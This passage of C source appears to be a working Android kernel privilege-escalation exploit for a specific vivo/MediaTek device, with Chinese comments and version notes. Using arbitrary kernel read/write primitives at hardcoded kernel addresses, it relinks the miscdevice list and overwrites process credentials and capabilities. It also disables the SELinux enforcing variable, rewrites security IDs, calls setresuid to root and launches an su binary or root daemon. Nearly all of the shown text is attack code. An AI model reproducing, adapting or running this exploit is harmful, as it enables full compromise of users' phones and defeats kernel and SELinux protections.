                { uint64_t _hn=0,_hp=0,_un=0,_up=0; br_kread(g_sel,&_hn,8); br_kread(g_sel+8,&_hp,8); br_kread(_ul,&_un,8); br_kread(_ul+8,&_up,8);
                  printf("FINM REBUILDLIST rb head.next=%#llx head.prev=%#llx ul.next=%#llx ul.prev=%#llx\n", (unsigned long long)_hn, (unsigned long long)_hp, (unsigned long long)_un, (unsigned long long)_up); fflush(stdout); }
              }
              if (getenv("KS_REBUILD2") && strcmp(getenv("KS_REBUILD2"), "0")) {
                /* v5.55: miscdevice list 节点（+slide），节点=struct+0x18。
                   设备匹配镜像 = backup/y76s_5.22.30_vmlinux.elf（exploit 的 cfi_jt 地址只在它出现）。
                   ashmem node = 0xffffff800a611718（backup: struct 0xffffff800a611700, ashmem_init→misc_register）。
                   v5.54 误用 work 镜像的 0xffffff800a611740（那里 minor=0/name NULL）→ ashmem 仍 ENODEV。 */
                static const uint64_t _nd[] = {
                  0xffffff800a610c90ULL, /* uhid (minor 239) */
                  0xffffff800a611718ULL, /* ashmem (dyn minor 107) */
                  0xffffff800a4b3488ULL, /* uinput (223) */
                  0xffffff800a57a580ULL, /* hw_random (183) */
                  0xffffff800a585198ULL, /* loop-control (237) */
                  0xffffff800a5fd048ULL, /* tun (200) */
                  0xffffff800a557b38ULL, /* fuse (229) */
                  0xffffff800a60da90ULL, /* device-mapper (236) */
                  0xffffff800a5e8ab8ULL, /* RT_Monitor (dyn) */
                  0xffffff800a607618ULL, /* mtp_usb (dyn) */
                  0xffffff800a6117b0ULL, /* alarm (106) */
                  0xffffff800a623aa8ULL, /* smartpa (103) */
                  0xffffff800a630240ULL, /* vivo_audio_ktv_dev (101) */
                  0xffffff800a5c6668ULL, /* vivo_sensorhub (119) */
                  0xffffff800a5ea450ULL, /* mdp_sync (114) */
                  0xffffff800a5f3968ULL, /* handshake_accessory (111) */
                  0xffffff800a6103e0ULL, /* misc-sd (108) */
                  0xffffff800a624048ULL, /* usip (102) */
                  0xffffff800a5b9b20ULL, /* gz_kree (125) */
                  0xffffff800a5bac78ULL, /* atf_log (124) */
                  0xffffff800a5bad78ULL, /* atf_raw_buf (123) */
                  0xffffff800a5e8790ULL, /* aed0 (117) */
                  0xffffff800a5e87e0ULL, /* aed1 (116) */
                  0xffffff800a5f3d28ULL, /* filedelete (110) */
                  0xffffff800a5bccb8ULL, /* mcupm (121) */
                  0xffffff800a5c7260ULL, /* scp (118) */
                  0xffffff800a5bbf78ULL, /* sspm (122) */
                  0xffffff800b0e26c8ULL, /* gbe (112) */
                  0xffffff800b0e2978ULL, /* cpu_loading (113) */
                };
                int _nn = (int)(sizeof(_nd)/sizeof(_nd[0]));
                if (getenv("KS_REBUILD2_BASE") && strcmp(getenv("KS_REBUILD2_BASE"), "0")) { _nn = 10; printf("FINM REBUILD2 base-only nodes=10\n"); fflush(stdout); }
                uint64_t _nodes[64];
                for (int _i = 0; _i < _nn; _i++) _nodes[_i] = _nd[_i];
                { const char *ov = getenv("KS_REBUILD2_ASHR");
                  if (ov && *ov) { _nodes[1] = strtoull(ov, 0, 0);
                    printf("FINM REBUILD2 ashr-override=%#llx\n", (unsigned long long)_nodes[1]); fflush(stdout); } }
                if (getenv("KS_ADD_ION") && strcmp(getenv("KS_ADD_ION"), "0") && !getenv("KS_NO_ADD_ION")) {   /* v5.57: ion 是动态对象；全局 ion_device@0xffffff800b258428(backup) */
                  uint64_t _gp = 0; int _gr = br_kread(0xffffff800b258428ULL + g_sel_slide, &_gp, 8);
                  printf("FINM ION-PTR r=%d p=%#llx\n", _gr, (unsigned long long)_gp); fflush(stdout);
                  if (_gr == 8 && ((_gp >> 48) == 0xffff)) {
                    uint64_t _mw = 0; int _mr = br_kread(_gp, &_mw, 8); uint32_t _mn = (uint32_t)_mw;
                    uint64_t _np = 0, _fp = 0; int _nr = br_kread(_gp + 8, &_np, 8); int _fr = br_kread(_gp + 0x10, &_fp, 8);
                    printf("FINM ION-PTR minor=%u r=%d namep=%#llx(r=%d) fops=%#llx(r=%d) node=%#llx\n",
                           _mn, _mr, (unsigned long long)_np, _nr, (unsigned long long)_fp, _fr, (unsigned long long)(_gp + 0x18)); fflush(stdout);
                    if (_mr == 8 && _mn == 127 && ((_np >> 48) == 0xffff) && ((_fp >> 48) == 0xffff) && _nn < 39) {
                      printf("FINM ION-ADD node=%#llx\n", (unsigned long long)(_gp + 0x18)); fflush(stdout);
                      _nodes[_nn++] = _gp + 0x18 - g_sel_slide;
                    }
                  }
                }
                { int _dup=0; for (int _i=0;_i<_nn;_i++) for (int _j=_i+1;_j<_nn;_j++) if (_nodes[_i]==_nodes[_j]) _dup++;
                  printf("FINM LINKCHK nodes=%d dup=%d\n", _nn, _dup); fflush(stdout); }
                if (getenv("KS_WALKORIG") && strcmp(getenv("KS_WALKORIG"), "0")) {
                  /* 从 ion 节点沿原始 misc_list 的 prev/next 枚举全部真实节点（exploit 只破坏 head 链接） */
                  uint64_t _igp = 0; br_kread(0xffffff800b258428ULL + g_sel_slide, &_igp, 8);
                  printf("FINM WALKORIG ion=%#llx\n", (unsigned long long)_igp); fflush(stdout);
                  if (_igp && ((_igp >> 48) == 0xffff)) {
                    uint64_t _n0 = _igp + 0x18; int _added = 0;
                    for (int _dir = 0; _dir < 2; _dir++) {
                      uint64_t _n = 0;
                      if (_dir == 0) br_kread(_n0, &_n, 8); else br_kread(_n0 + 8, &_n, 8);
                      for (int _i = 0; _i < 64 && _n && _n != g_sel && ((_n >> 48) == 0xffff); _i++) {
                        uint64_t _st = _n - 0x18, _mn = 0, _np = 0; br_kread(_st, &_mn, 8); br_kread(_st + 8, &_np, 8);
                        char _ns[16]; memset(_ns, 0, 16); int _ok = 0;
                        if (_np && ((_np >> 48) == 0xffff)) { for (int _k=0;_k<2;_k++){ uint64_t _w=0; br_kread(_np+8*_k,&_w,8); memcpy(_ns+8*_k,&_w,8); }
                          _ok = ((uint32_t)_mn > 0 && (uint32_t)_mn < 256 && (unsigned char)_ns[0] >= 0x21 && (unsigned char)_ns[0] < 0x7f); }
                        if (getenv("KS_WALKDBG")) { printf("WALKDBG dir=%d node=%#llx minor=%u '%.16s' ok=%d\n", _dir, (unsigned long long)_n, (uint32_t)_mn, _ns, _ok); fflush(stdout); }
                        if (_ok) {
                          int _dup = 0;
                          for (int _j = 0; _j < _nn; _j++) if (_nodes[_j] + g_sel_slide == _n) { _dup = 1; break; }
                          if (!_dup && _nn < 60) { _nodes[_nn++] = _n - g_sel_slide; _added++; }
                          if (_dup) printf("FINM WALKORIG dup minor=%u '%.16s'\n", (uint32_t)_mn, _ns);
                        } else printf("FINM WALKORIG skip node=%#llx minor=%u\n", (unsigned long long)_n, (uint32_t)_mn);
                        uint64_t _nx = 0; if (_dir == 0) br_kread(_n, &_nx, 8); else br_kread(_n + 8, &_nx, 8);
                        if (_nx == _n) break; _n = _nx;
                      }
                    }
                    printf("FINM WALKORIG added=%d nn=%d\n", _added, _nn); fflush(stdout);
                  }
                }
                if (getenv("KS_ADD_PMQOS") && strcmp(getenv("KS_ADD_PMQOS"), "0")) {
                  /* pm_qos 的 4 个 miscdevice（对象+8 为 miscdevice，node=对象+0x20）；
                     pm_qos_array@0xffffff8009baf900（backup 镜像）；只有 4 个实际注册（/dev 100/99/98/97） */
                  static const uint64_t _pq[] = {
                    0xffffff800a4e5ad0ULL, /* cpu_dma_latency (100) */
                    0xffffff800a4e5b30ULL, /* network_latency (99) */
                    0xffffff800a4e5b90ULL, /* network_throughput (98) */
                    0xffffff800a4e5bf0ULL, /* memory_bandwidth (97) */
                  };
                  for (int _i = 0; _i < 4 && _nn < 39; _i++) {
                    _nodes[_nn++] = _pq[_i];
                    printf("FINM PMQOS-ADD node=%#llx\n", (unsigned long long)_pq[_i]); fflush(stdout);
                  }
                }
                if (getenv("KS_ADD_MALI") && strcmp(getenv("KS_ADD_MALI"), "0")) {
                  /* mali0: kbase_device list head 0xffffff800a5bed28(backup)；&kbdev->list=kbdev+0x10，
                     miscdevice=kbdev+0x28，node=kbdev+0x40 = list.next+0x30 */
                  uint64_t _khead = 0xffffff800a5bed28ULL + g_sel_slide, _L = 0;
                  int _kr = br_kread(_khead, &_L, 8);
                  printf("FINM MALI-LIST head=%#llx r=%d next=%#llx\n", (unsigned long long)_khead, _kr, (unsigned long long)_L); fflush(stdout);
                  if (_kr == 8 && _L && _L != _khead && ((_L >> 48) == 0xffff)) {
                    uint64_t _mn = 0, _np = 0, _fp = 0;
                    br_kread(_L + 0x18, &_mn, 8); br_kread(_L + 0x20, &_np, 8); br_kread(_L + 0x28, &_fp, 8);
                    printf("FINM MALI-PTR minor=%u namep=%#llx fops=%#llx node=%#llx\n", (uint32_t)_mn, (unsigned long long)_np, (unsigned long long)_fp, (unsigned long long)(_L + 0x30)); fflush(stdout);
                    if ((uint32_t)_mn == 120 && ((_np >> 48) == 0xffff) && ((_fp >> 48) == 0xffff) && _nn < 39) {
                      _nodes[_nn++] = _L + 0x30 - g_sel_slide;
                      printf("FINM MALI-ADD node=%#llx\n", (unsigned long long)(_L + 0x30)); fflush(stdout);
                    }
                  }
                }
                if (getenv("KS_ADD_MMP") && strcmp(getenv("KS_ADD_MMP"), "0")) {
                  /* mmp: mmprofile_init 把 miscdevice(x0) 存入全局 0xffffff800aa06de0；minor 126, name="mmp"(0xffffff80098dcd28), fops=0xffffff8009c17cf8 */
                  uint64_t _gp = 0; int _r = br_kread(0xffffff800aa06de0ULL + g_sel_slide, &_gp, 8);
                  printf("FINM MMP-PTR r=%d p=%#llx\n", _r, (unsigned long long)_gp); fflush(stdout);
                  if (_r == 8 && _gp && ((_gp >> 48) == 0xffff)) {
                    uint64_t _mn=0,_np=0,_fp=0; br_kread(_gp,&_mn,8); br_kread(_gp+8,&_np,8); br_kread(_gp+0x10,&_fp,8);
                    char _ns[8]; memset(_ns,0,8); { uint64_t _w=0; if ((_np>>48)==0xffff) br_kread(_np,&_w,8); memcpy(_ns,&_w,8); }
                    printf("FINM MMP-PTR minor=%u nameptr=%#llx fops=%#llx str='%.8s'\n", (uint32_t)_mn, (unsigned long long)_np, (unsigned long long)_fp, _ns); fflush(stdout);
                    if ((uint32_t)_mn == 126 && ((_np>>48)==0xffff) && ((_fp>>48)==0xffff) && !strncmp(_ns,"mmp",3) && _nn < 40) {
                      _nodes[_nn++] = _gp + 0x18 - g_sel_slide;
                      printf("FINM MMP-ADD node=%#llx\n", (unsigned long long)(_gp+0x18)); fflush(stdout);
                    }
                  }
                }
                if (getenv("KS_ADD_LOGS") && strcmp(getenv("KS_ADD_LOGS"), "0")) {
                  /* log_common/log_drop: create_log 的日志链表头 0xffffff800a4c19a0；obj 链表节点@obj+0xc8，miscdevice=obj+8，node=obj+0x20=listnode-0xa8 */
                  uint64_t _lh = 0xffffff800a4c19a0ULL + g_sel_slide, _L = 0; br_kread(_lh, &_L, 8);
                  for (int _i = 0; _i < 16 && _L && _L != _lh; _i++) {
                    uint64_t _obj = _L - 0xc8, _np = 0; br_kread(_obj + 0x10, &_np, 8);
                    char _ns[16]; memset(_ns,0,16);
                    if (_np && ((_np>>48)==0xffff)) { for (int _k=0;_k<2;_k++){ uint64_t _w=0; br_kread(_np+8*_k,&_w,8); memcpy(_ns+8*_k,&_w,8); } }
                    printf("FINM LOG-LIST i=%d node=%#llx name='%.16s'\n", _i, (unsigned long long)_L, _ns); fflush(stdout);
                    if ((!strncmp(_ns,"log_common",10) || !strncmp(_ns,"log_drop",8)) && _nn < 40) {
                      uint64_t _mnode = _L - 0xa8;
                      _nodes[_nn++] = _mnode - g_sel_slide;
                      printf("FINM LOG-ADD name='%.16s' node=%#llx\n", _ns, (unsigned long long)_mnode); fflush(stdout);
                    }
                    uint64_t _nx = 0; br_kread(_L, &_nx, 8); if (_nx == _L) break; _L = _nx;
                  }
                }
                uint64_t _prev = g_sel; int _ok = 0;
                for (int _i = 0; _i < _nn; _i++) {
                  uint64_t _n = _nodes[_i] + g_sel_slide;
                  int _w1 = br_kwrite(_prev, &_n, 8); int _w2 = br_kwrite(_n + 8, &_prev, 8);
                  if (_w1 == 8 && _w2 == 8) _ok++;
                  _prev = _n;
                }
                int _w3 = br_kwrite(_prev, &g_sel, 8); int _w4 = br_kwrite(g_sel + 8, &_prev, 8);
                printf("FINM REBUILD2 nodes=%d ok=%d lastw=%d/%d\n", _nn, _ok, _w3, _w4); fflush(stdout);
                { uint64_t _hn=0,_hp=0; br_kread(g_sel,&_hn,8); br_kread(g_sel+8,&_hp,8);
                  printf("FINM REBUILD2 rb head.next=%#llx head.prev=%#llx\n", (unsigned long long)_hn, (unsigned long long)_hp); fflush(stdout); }
                { uint64_t _p=0,_v=0; int _st=0,_closed=0;
                  if (br_kread(g_sel,&_v,8)==8) _p=_v;
                  uint64_t _prevn=g_sel;
                  while (_p && _p != g_sel && _st < 60) {
                    uint64_t _nx=0,_pv=0; br_kread(_p,&_nx,8); br_kread(_p+8,&_pv,8);
                    if (_pv != _prevn) { printf("FINM LINKCHK break node=%#llx prev=%#llx want=%#llx\n", (unsigned long long)_p, (unsigned long long)_pv, (unsigned long long)_prevn); fflush(stdout); break; }
                    _prevn=_p; _p=_nx; _st++;
                  }
                  if (_p == g_sel) _closed=1;
                  printf("FINM LINKCHK walked=%d closed=%d\n", _st, _closed); fflush(stdout); }
              }
              if (getenv("KS_ADD_WLAN") && strcmp(getenv("KS_ADD_WLAN"), "0")) {
                uint64_t _mh = 0xffffff800a530138ULL + g_sel_slide, _n = 0;
                int _mr = br_kread(_mh, &_n, 8);
                printf("FINM WLAN-LIST head=%#llx r=%d next=%#llx\n", (unsigned long long)_mh, _mr, (unsigned long long)_n); fflush(stdout);
                int _found = 0;
                for (int _it = 0; _it < 64 && _mr == 8 && _n && _n != _mh && !_found; _it++) {
                  char _nm[24]; memset(_nm, 0, sizeof _nm);
                  for (int _k = 0; _k < 3; _k++) { uint64_t _w = 0; br_kread(_n + 0x10 + 8*_k, &_w, 8); memcpy(_nm + 8*_k, &_w, 8); }
                  if (!strncmp(_nm, "wlan_drv_gen4m", 14)) {
                    uint64_t _modp = _n - 8; int _boff = 0x180; uint64_t _base = 0;
                    br_kread(_modp + 0x180, &_base, 8);   /* core_layout.base (v5.66 dump 实测) */
                    printf("FINM WLAN-MOD name=%.20s listnode=%#llx off=%#x base=%#llx\n", _nm, (unsigned long long)_n, _boff, (unsigned long long)_base); fflush(stdout);
                    if (_base && ((_base >> 48) == 0xffff)) {
                      uint64_t _mn = 0, _np = 0, _fp = 0;
                      br_kread(_base + 0x1e4a90, &_mn, 8); br_kread(_base + 0x1e4a98, &_np, 8); br_kread(_base + 0x1e4aa0, &_fp, 8);
                      char _ns[8]; memset(_ns, 0, sizeof _ns); { uint64_t _w = 0; br_kread(_base + 0x16bc12, &_w, 8); memcpy(_ns, &_w, 8); }
                      printf("FINM WLAN-PTR minor=%u nameptr=%#llx fops=%#llx str='%.8s'\n", (uint32_t)_mn, (unsigned long long)_np, (unsigned long long)_fp, _ns); fflush(stdout);
                      if ((uint32_t)_mn == 94 && ((_np >> 48) == 0xffff) && !strncmp(_ns, "wlan", 4)) {   /* wlan: fops 可为 NULL */
                        uint64_t _wn = _base + 0x1e4aa8, _tail = 0; br_kread(g_sel + 8, &_tail, 8);
                        printf("FINM WLAN-ADD node=%#llx tail=%#llx\n", (unsigned long long)_wn, (unsigned long long)_tail); fflush(stdout);
                        int _w1 = br_kwrite(_wn, &g_sel, 8); int _w2 = br_kwrite(_wn + 8, &_tail, 8);
                        int _w3 = br_kwrite(_tail, &_wn, 8); int _w4 = br_kwrite(g_sel + 8, &_wn, 8);
                        printf("FINM WLAN-LINK w=%d/%d/%d/%d\n", _w1, _w2, _w3, _w4); fflush(stdout);
                        _found = 1;
                      }
                    }
                  }
                  if (!_found) { uint64_t _nx = 0; br_kread(_n, &_nx, 8); if (_nx == _n) break; _n = _nx; }
                }
                if (!_found) printf("FINM WLAN-SKIP not-found\n"), fflush(stdout);
              }

              if (getenv("KS_WRITETEST")) {
                uint64_t _wa = 0xffffff800b258428ULL + g_sel_slide;
                const char *_we = getenv("KS_WT_ADDR"); if (_we && *_we) _wa = strtoull(_we,0,0);
                uint64_t _v0=0,_v1=0; int _r0=br_kread(_wa,&_v0,8);
                int _w = br_kwrite(_wa,&_v0,8);
                int _r1=br_kread(_wa,&_v1,8);
                printf("FINM WTEST addr=%#llx r0=%d v0=%#llx w=%d r1=%d v1=%#llx eq=%d\n",
                       (unsigned long long)_wa,_r0,(unsigned long long)_v0,_w,_r1,(unsigned long long)_v1,(int)(_v0==_v1));
                fflush(stdout);
              }
              if (getenv("KS_FDWRITE")) {
                if (g_child_fd >= 0) { lseek(g_child_fd, 0, SEEK_SET); char _fb[96]; int _fn = snprintf(_fb, sizeof _fb, "FDWRITE pid=%d uid=%d euid=%d\n", (int)getpid(), (int)getuid(), (int)geteuid());
                  ssize_t _fw = write(g_child_fd, _fb, (size_t)_fn); printf("FINM FDWRITE w=%zd\n", _fw); fflush(stdout); }
                else printf("FINM FDWRITE no-fd\n"), fflush(stdout);
              }
              if (getenv("KS_ROOTOP")) {
                { int _f = open("/data/.gl_rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0600); int _e = errno; printf("FINM ROOTOP open /data/.gl_rootproof=%d errno=%d\n", _f, _e); fflush(stdout);
                  if (_f >= 0) { ssize_t _w = write(_f, "GLROOT\n", 7); printf("FINM ROOTOP write=%zd\n", _w); fflush(stdout); close(_f); } }
                { int _g = open("/proc/last_kmsg", O_RDONLY); printf("FINM ROOTOP open last_kmsg=%d errno=%d\n", _g, errno); if (_g >= 0) close(_g); fflush(stdout); }
              }
              if (getenv("KS_PARK_W2")) { printf("PARK-W2 tid=%d\n", (int)syscall(SYS_gettid)); fflush(stdout); for (;;) pause(); }

              if (getenv("KS_SETUID")) { int _sr = (int)syscall(SYS_setresuid, 0, 0, 0); int _sgr = (int)syscall(SYS_setresgid, 0, 0, 0); printf("FINM SETUID r=%d rg=%d uid=%d euid=%d\n", _sr, _sgr, (int)getuid(), (int)geteuid()); fflush(stdout); }

              if (getenv("KS_SELW")) { uint32_t _z4 = 0; int _sw = br_kwrite(0xffffff8009e8e36cULL + g_sel_slide, &_z4, 4); printf("FINM SELW sel_var w=%d\n", _sw); fflush(stdout); }
              if (getenv("KS_SELWOP")) {
                { int _f = open("/data/.gl_rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0600); printf("FINM SELWOP open rootproof=%d errno=%d\n", _f, errno); if (_f >= 0) { ssize_t _w = write(_f, "GLROOT-SELW\n", 13); printf("FINM SELWOP write=%zd\n", _w); fflush(stdout); close(_f); } fflush(stdout); }
                { int _g = open("/proc/last_kmsg", O_RDONLY); printf("FINM SELWOP open last_kmsg=%d errno=%d\n", _g, errno); if (_g >= 0) close(_g); fflush(stdout); }
              }

              if (getenv("KS_SETUID2")) { int _sr2 = (int)syscall(SYS_setresuid, 0, 0, 0); int _sgr2 = (int)syscall(SYS_setresgid, 0, 0, 0); printf("FINM SETUID2 r=%d rg=%d uid=%d euid=%d\n", _sr2, _sgr2, (int)getuid(), (int)geteuid()); fflush(stdout); }
              if (getenv("KS_BLOBLAYOUT")) { uint64_t _tsb = tc_tsec; if (!_tsb) br_bid_ptr(tc_cred + 0x78, &_tsb);
                if (_tsb) { uint32_t _b0=0,_b1=0,_b2=0,_b3=0; br_kread(_tsb, &_b0, 4); br_kread(_tsb+4, &_b1, 4); br_kread(_tsb+8, &_b2, 4); br_kread(_tsb+12, &_b3, 4);
                  printf("FINM BLOBLAYOUT blob=%#llx +0=%u +4=%u +8=%u +12=%u\n", (unsigned long long)_tsb, _b0, _b1, _b2, _b3); fflush(stdout); } }
              if (getenv("KS_RELBL")) {
                uint64_t _ic = 0, _ib = 0, _kv = 0; uint64_t _tsr = tc_tsec; if (!_tsr) br_bid_ptr(tc_cred + 0x78, &_tsr);
                br_bid_ptr(g_init_task + 0x638, &_ic); if (_ic) br_bid_ptr(_ic + 0x78, &_ib);
                if (_ib && _tsr) { br_kread(_ib + 4, &_kv, 8); printf("FINM RELBL initblob=%#llx kv=%#llx ourblob=%#llx\n", (unsigned long long)_ib, (unsigned long long)_kv, (unsigned long long)_tsr); fflush(stdout);
                  int _rw = br_kwrite(_tsr + 4, &_kv, 8);
                  { int _rf = open("/data/.gl_rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0600);
                    if (_rf >= 0) { ssize_t _rq = write(_rf, "GLROOT-RACE\n", 12); (void)_rq; close(_rf); }
                    printf("FINM RELBL write w=%d race-open=%d errno=%d\n", _rw, _rf, errno); fflush(stdout); } }
                else printf("FINM RELBL fail ic=%#llx ib=%#llx ts=%#llx\n", (unsigned long long)_ic, (unsigned long long)_ib, (unsigned long long)_tsr);
                fflush(stdout);
              }
              if (getenv("KS_SIDW")) {
                uint64_t _ts3 = tc_tsec; if (!_ts3) br_bid_ptr(tc_cred + 0x78, &_ts3);
                if (_ts3) { uint32_t _cur3 = 0; int _cr3 = br_kread(_ts3 + 4, &_cur3, 4);
                  uint32_t _sid3 = getenv("KS_SIDW_SAME") ? _cur3 : (getenv("KS_SIDVAL") ? (uint32_t)atoi(getenv("KS_SIDVAL")) : 30);
                  printf("FINM SIDW pre tsec=%#llx oldsid=%u r=%d new=%u\n", (unsigned long long)_ts3, _cur3, _cr3, _sid3); fflush(stdout);
                  if (getenv("KS_SIDHELPER")) { pthread_t _ht; if (pthread_create(&_ht, NULL, sid_helper_fn, NULL) == 0) { g_sid_flag = 1; } }
                  int _sw3 = br_kwrite(_ts3 + 4, &_sid3, 4);
                  if (getenv("KS_SIDWOP")) {
                    { int _f = open("/data/.gl_rootproof", O_WRONLY|O_CREAT|O_TRUNC, 0600); printf("FINM SIDWOP open rootproof=%d errno=%d\n", _f, errno); if (_f >= 0) { ssize_t _w = write(_f, "GLROOT-SIDW\n", 13); printf("FINM SIDWOP write=%zd\n", _w); fflush(stdout); close(_f); } fflush(stdout); }
                    { int _g = open("/proc/last_kmsg", O_RDONLY); printf("FINM SIDWOP open last_kmsg=%d errno=%d\n", _g, errno); if (_g >= 0) close(_g); fflush(stdout); }
                  }
                  printf("FINM SIDW tsec=%#llx w=%d\n", (unsigned long long)_ts3, _sw3); if (getenv("KS_SIDW_SPIN")) { for (;;) __asm__ __volatile__("yield"); } }
                else printf("FINM SIDW no-tsec\n");
                fflush(stdout);
              }

              if (getenv("KS_STATUS2")) {
                FILE *sf2 = fopen("/proc/self/status", "r"); char ln2[256];
                while (sf2 && fgets(ln2, sizeof ln2, sf2)) {
                  if (!strncmp(ln2,"Uid:",4)||!strncmp(ln2,"Gid:",4)||!strncmp(ln2,"CapEff:",7)||!strncmp(ln2,"CapPrm:",7)||!strncmp(ln2,"Seccomp:",8)||!strncmp(ln2,"NoNewPrivs:",11)||!strncmp(ln2,"SigPnd:",7)||!strncmp(ln2,"ShdPnd:",7)||!strncmp(ln2,"SigBlk:",7)||!strncmp(ln2,"SigIgn:",7)||!strncmp(ln2,"SigCgt:",7)||!strncmp(ln2,"Threads:",8)) { printf("STATUS2 %s", ln2); } }
                if (sf2) fclose(sf2); fflush(stdout);
              }


              if (getenv("KS_CAPDUMP")) {
                dump_caps_file("/data/local/tmp/stat2_parent.txt");
                { pid_t c1 = fork(); if (c1 == 0) { dump_caps_file("/data/local/tmp/stat2_fork.txt"); _exit(0); } }
                { pid_t c2 = fork(); if (c2 == 0) { prctl(28, 0, 0, 0, 0); execl(g_self, g_self, "dumpcaps", "/data/local/tmp/stat2_exec.txt", (char*)NULL); _exit(1); } }
                /* ★ 对照：exec 前 capset(permitted+inheritable 满) + ambient raise */
                { pid_t c3 = fork(); if (c3 == 0) {
                    { struct { uint32_t version; int pid; } ch; struct { uint32_t effective, permitted, inheritable; } cd[2]; int i;
                      memset(&ch, 0, sizeof ch); memset(cd, 0, sizeof cd);
                      ch.version = 0x20080522;
                      for (i = 0; i < 64; i++) { cd[i/32].permitted |= (uint32_t)(1ULL<<(i%32)); cd[i/32].inheritable |= (uint32_t)(1ULL<<(i%32)); }
                      if (syscall(SYS_capset, &ch, cd) != 0) { dprintf(1, "FINM amb: capset fail errno=%d\n", errno); }
                      { int raised = 0; for (i = 0; i < 64; i++) if (prctl(47, 2, i, 0, 0) == 0) raised++;
                        dprintf(1, "FINM amb: raised=%d\n", raised); } }
                    prctl(28, 0, 0, 0, 0);
                    execl(g_self, g_self, "dumpcaps", "/data/local/tmp/stat2_exec_amb.txt", (char*)NULL); _exit(1); } }
              }
              if (getenv("KS_RC2") && tc_real && tc_real != tc_cred) {
                unsigned char z2[0x20]; memset(z2, 0, sizeof z2);
                int rw1 = br_kwrite(tc_real + 0x04, z2, 0x20);
                uint64_t cp2[5] = {0, 0x3fffffffffULL, 0x3fffffffffULL, 0x3fffffffffULL, 0};
                int rw2 = br_kwrite(tc_real + 0x28, cp2, 0x28);
                printf("FINM rc2 real_cred uid/caps w=%d/%d\n", rw1, rw2); fflush(stdout);
              }
              if (getenv("KS_HEAL2")) {
                /* Y7s heal: backward walk from head.prev (untouched by the erase),
                   restore head.next = first real node (D1). */
                uint64_t A = g_sel, dn = 0;
                br_bid8(A + 8, &dn);
                printf("FINM heal: head.prev=%#llx\n", (unsigned long long)dn); fflush(stdout);
                uint64_t cur = dn;
                for (int h = 0; h < 4096; h++) {
                  uint64_t prev = 0;
                  br_kread(cur + 8, &prev, 8);
                  if (prev == A) break;
                  cur = prev;
                }
                int hr = br_kwrite(A, &cur, 8);
                uint64_t chk = 0; br_bid8(A, &chk);
                printf("FINM heal: D1=%#llx restore w=%d head.next=%#llx\n", (unsigned long long)cur, hr, (unsigned long long)chk); fflush(stdout);
              }
              if (getenv("KS_INSTALL")) {
                if (getenv("KS_RESTORE") && g_uhid_fops_orig) { br_kwrite(g_uhid_slot, &g_uhid_fops_orig, 8); printf("FINM preinstall uhid_fops restored=%#llx\n", (unsigned long long)g_uhid_fops_orig); fflush(stdout); }
                if (getenv("KS_FOPNULL_PREINSTALL")) { int _pr = fop_null_surgery("pre-install"); printf("FINM preinstall fopnull r=%d\n", _pr); fflush(stdout); }
                rd_install_root();
                printf("FINM install: holding (sleep) \n"); fflush(stdout);
                for (;;) { sleep(3600); } }
              if (getenv("KS_SUD")) {
                const char *sup = getenv("KS_SU"); if (!sup) sup = "/data/local/tmp/root-debug/su";
                printf("FINM sud: exec %s (uid=%d euid=%d)\n", sup, getuid(), geteuid()); fflush(stdout);
                { size_t L = strlen(sup);
                  if (L > 3 && !strcmp(sup + L - 3, ".sh")) execl("/system/bin/sh", "sh", sup, (char *)NULL);
                  else execl(sup, "su", "-d", (char *)NULL); }
                printf("FINM sud execl failed errno=%d\n", errno); fflush(stdout);
              }
              if (getenv("KS_FORKT3")) { int cp3 = fork();
                if (cp3 == 0) { dprintf(1, "FINM post-w2 fork child ok uid=%d euid=%d\n", getuid(), geteuid()); _exit(0); }
                printf("FINM post-w2 fork parent ret=%d\n", cp3); fflush(stdout); }
              if (getenv("KS_CFIPATCH2") && self_task) {
                uint64_t mm = 0, pgd = 0;
                br_bid_ptr(self_task + 0x558, &mm);
                printf("FINM cf2 task=%#llx mm=%#llx\n", (unsigned long long)self_task, (unsigned long long)mm); fflush(stdout);
                if (mm) { br_bid_ptr(mm + 0x48, &pgd); printf("FINM cf2 pgd=%#llx\n", (unsigned long long)pgd); fflush(stdout); }
                if (mm && pgd) {
                  if (getenv("KS_CF2EXEC")) { for (int _mo = 0; _mo < 0x50; _mo += 8) { uint64_t _mv = 0; br_kread(mm + (uint64_t)_mo, &_mv, 8);
                    printf("FINM cf2 mm+%#x=%#llx\n", _mo, (unsigned long long)_mv); fflush(stdout); } }
                  if (getenv("KS_CF2EXEC")) {
                    uint64_t _vmm = 0; br_kread(mm, &_vmm, 8);
                    printf("FINM cf2 vmalist head=%#llx\n", (unsigned long long)_vmm); fflush(stdout);
                    uint64_t _v = _vmm; int _found = 0;
                    for (int _i = 0; _i < 40 && _v; _i++) {
                      uint64_t _vs = 0, _ve = 0, _vn = 0;
                      br_kread(_v, &_vs, 8); br_kread(_v + 8, &_ve, 8); br_kread(_v + 0x10, &_vn, 8);
                      if (_i < 6 || (_vs <= 0x400000ULL && 0x400000ULL < _ve))
                        printf("FINM cf2 vma[%d] at=%#llx s=%#llx e=%#llx next=%#llx\n", _i, (unsigned long long)_v, (unsigned long long)_vs, (unsigned long long)_ve, (unsigned long long)_vn); fflush(stdout);
                      if (_vs <= 0x400000ULL && 0x400000ULL < _ve) {
                        _found = 1;
                        for (int _o = 0x40; _o < 0xa8; _o += 8) { uint64_t _w = 0; br_kread(_v + (uint64_t)_o, &_w, 8);
                          printf("FINM cf2 vma+%#x=%#llx\n", _o, (unsigned long long)_w); fflush(stdout); }
                        { uint64_t _vo = 0; br_kread(_v + 0x90, &_vo, 8);
                          printf("FINM cf2 vm_ops=%#llx\n", (unsigned long long)_vo); fflush(stdout);
                          if (_vo) for (int _o = 0; _o < 0x80; _o += 8) { uint64_t _w = 0; br_kread(_vo + (uint64_t)_o, &_w, 8);
                            printf("FINM cf2 vmops+%#x=%#llx\n", _o, (unsigned long long)_w); fflush(stdout); } }
                        break; }
                      _v = _vn;
                    }
                    printf("FINM cf2 vma walk done found=%d\n", _found); fflush(stdout);
                  }
                  if (getenv("KS_CF2FDS")) {
                    uint64_t _fs = 0, _fdt = 0;
                    br_kread(self_task + 0x818, &_fs, 8);
                    printf("FINM cf2 files=%#llx\n", (unsigned long long)_fs); fflush(stdout);
                    if (_fs) { br_kread(_fs + 0x20, &_fdt, 8); printf("FINM cf2 fdt=%#llx\n", (unsigned long long)_fdt); fflush(stdout); }
                    if (_fdt) {
                      uint32_t _nf = 0; br_kread(_fdt, &_nf, 4);
